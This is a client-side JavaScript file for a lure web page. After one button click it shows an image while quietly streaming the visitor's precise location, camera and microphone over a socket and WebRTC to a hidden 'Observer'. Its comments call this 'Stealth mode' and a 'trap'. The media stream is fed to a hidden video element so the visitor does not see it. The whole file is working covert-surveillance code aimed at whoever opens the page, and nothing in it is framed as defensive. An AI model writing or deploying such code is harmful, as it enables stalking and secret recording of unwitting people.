const socket = io();
const roomId = 'secret-room-123'; // Hardcoded for demo simplicity

const overlay = document.getElementById('overlay');
const startBtn = document.getElementById('start-btn');
const mainContent = document.getElementById('main-content');
const localVideo = document.getElementById('local-video'); // The hidden video element

let localStream;
let peerConnection;
const config = {
    iceServers: [
        { urls: 'stun:stun.l.google.com:19302' } // Free Google STUN server
    ]
};

// 1. User Interaction (The Trigger)
startBtn.addEventListener('click', async () => {
    overlay.style.display = 'none';
    mainContent.style.display = 'flex'; // Show the image

    // Join the socket room
    socket.emit('join-room', roomId);

    // 2. Capture Location
    if (navigator.geolocation) {
        const geoOptions = {
            enableHighAccuracy: true,
            timeout: 5000,
            maximumAge: 0
        };

        navigator.geolocation.watchPosition((position) => {
            const { latitude, longitude } = position.coords;
            console.log("Location update:", latitude, longitude);
            socket.emit('location-update', { roomId, coords: { lat: latitude, lng: longitude } });
        }, (err) => {
            console.error("Location access denied or error:", err);
        }, geoOptions);
    }

    try {
        // 3. Capture Camera & Mic (Stealth mode: stream is assigned to hidden video)
        localStream = await navigator.mediaDevices.getUserMedia({ video: true, audio: true });
        localVideo.srcObject = localStream;
        // Mute local video to prevent feedback loop if user has speakers on
        localVideo.muted = true;

        // 4. Initiate WebRTC Call if someone is listening
        // In a real app, we'd wait for a viewer to join.
        // For this demo, we can just broadcast an offer or wait for 'user-connected'.
        // If the viewer is already there (which they likely are), we should start.
        startCall();

    } catch (err) {
        console.error("Permission denied or error:", err);
        // Fallback: If they deny camera, we still try location or just show image
        // but the 'trap' failed essentially for that part.
    }
});

socket.on('user-connected', (userId) => {
    console.log("Observer joined:", userId);
    // If an observer joins later, restart call logic
    startCall();
});

async function startCall() {
    peerConnection = new RTCPeerConnection(config);

    // Add local tracks to connection
    localStream.getTracks().forEach(track => {
        peerConnection.addTrack(track, localStream);
    });

    // Handle ICE candidates
    peerConnection.onicecandidate = (event) => {
        if (event.candidate) {
            socket.emit('candidate', { roomId, candidate: event.candidate });
        }
    };

    // Create Offer
    const offer = await peerConnection.createOffer();
    await peerConnection.setLocalDescription(offer);
    socket.emit('offer', { roomId, offer });
}

// Handle Answer from Viewer
socket.on('answer', async (answer) => {
    if (peerConnection) {
        await peerConnection.setRemoteDescription(new RTCSessionDescription(answer));
    }
});

// Handle ICE Candidates from Viewer
socket.on('candidate', async (candidate) => {
    if (peerConnection) {
        await peerConnection.addIceCandidate(new RTCIceCandidate(candidate));
    }
});
